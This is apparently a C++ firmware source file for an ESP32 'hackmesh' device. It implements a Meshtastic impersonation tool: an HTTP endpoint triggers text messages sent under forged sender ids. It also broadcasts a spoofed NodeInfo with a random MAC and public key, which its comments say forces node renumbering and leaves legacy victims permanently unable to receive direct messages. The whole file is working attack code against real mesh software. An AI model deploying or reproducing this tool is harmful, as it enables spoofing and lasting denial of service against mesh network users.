#include "impersonate.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshpkt.h"

namespace hm {

void Impersonate::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  api.post("/api/tools/impersonate", [](Req &req, Res &res) {
    controlPostBody(CMD_IMPERSONATE, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void Impersonate::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_Impersonate cmd = hackmesh_Impersonate_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_Impersonate_fields, &cmd)) {
    logf("impersonate: bad protobuf");
    return;
  }
  uint32_t from = cmd.from ? cmd.from : (esp_random() | 0x80000000u);  // valid non-zero id
  uint32_t to = cmd.to ? cmd.to : 0xFFFFFFFFu;                          // 0 => broadcast
  uint8_t chan = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  if (cmd.nodeinfo_wipe) {
    sendNodeInfoWipe(from, to, chan, cmd.key.bytes, cmd.key.size);
    logf("impersonate: WIPE from=0x%08x to=0x%08x ch=0x%02x", from, to, chan);
    return;
  }
  sendText(from, to, chan, cmd.key.bytes, cmd.key.size, cmd.text);
  logf("impersonate: from=0x%08x to=0x%08x ch=0x%02x \"%s\"", from, to, chan, cmd.text);
}

void Impersonate::sendNodeInfoWipe(uint32_t from, uint32_t to, uint8_t chan, const uint8_t *key,
                                   size_t keyLen) {
  if (!bus_) return;
  // A NodeInfo claiming to BE `from` (ideally the victim's own id) but with a
  // random foreign macaddr AND a random public_key. Two attacks in one packet:
  //  - fw <= 2.7.4 (the victim's own fw): mac conflict -> forced renumber on
  //    its next boot (see above).
  //  - any RECIPIENT fw: the random pubkey plants a key for the victim. On
  //    >= 2.6.3 the key is PINNED (keyless NodeInfo won't clear it, the real
  //    key is dropped as mismatch) -> every sender "Use PKI!"s with the
  //    random key -> a legacy (pre-2.5, no-PKI) victim can never receive DMs
  //    again — permanent, upgrade-proof DM deafness. (docs/impersonate.md)
  hackmesh_MeshUser user = hackmesh_MeshUser_init_zero;
  snprintf(user.id, sizeof(user.id), "!%08x", from);
  strlcpy(user.long_name, "Meshtastic 0000", sizeof(user.long_name));
  strlcpy(user.short_name, "0000", sizeof(user.short_name));
  uint32_t r1 = esp_random(), r2 = esp_random();
  user.macaddr.size = 6;
  memcpy(user.macaddr.bytes, &r1, 4);
  memcpy(user.macaddr.bytes + 4, &r2, 2);  // foreign mac — that's the whole point
  user.hw_model = 43;                      // HELTEC_V3 (real model, else ignored)
  user.public_key.size = 32;               // random key — the DM-lockout poison
  for (int i = 0; i < 32; i += 4) {
    uint32_t r = esp_random();
    memcpy(user.public_key.bytes + i, &r, 4);
  }
  uint8_t ub[96];
  pb_ostream_t uos = pb_ostream_from_buffer(ub, sizeof(ub));
  if (!pb_encode(&uos, hackmesh_MeshUser_fields, &user)) return;
  MeshSendOpts o;
  o.to = to;               // broadcast: everyone (incl. the victim) updates
  o.from = from;           // the victim's own id
  o.channel = chan;
  o.key = key;
  o.keyLen = keyLen;
  o.portnum = 4;           // NODEINFO_APP
  o.payload = ub;
  o.payloadLen = uos.bytes_written;
  o.stampEpoch = true;
  meshSendPacket(bus_, o);
}

void Impersonate::sendText(uint32_t from, uint32_t to, uint8_t chan, const uint8_t *key,
                           size_t keyLen, const char *text) {
  if (!bus_) return;
  // Data{portnum=TEXT_MESSAGE_APP(1), payload=<raw UTF-8 text>}
  MeshSendOpts o;
  o.to = to;
  o.from = from;
  o.channel = chan;
  o.key = key;
  o.keyLen = keyLen;
  o.portnum = 1;  // TEXT_MESSAGE_APP
  o.payload = (const uint8_t *)text;
  o.payloadLen = strlen(text);
  o.stampEpoch = true;
  meshSendPacket(bus_, o);
}

}  // namespace hm
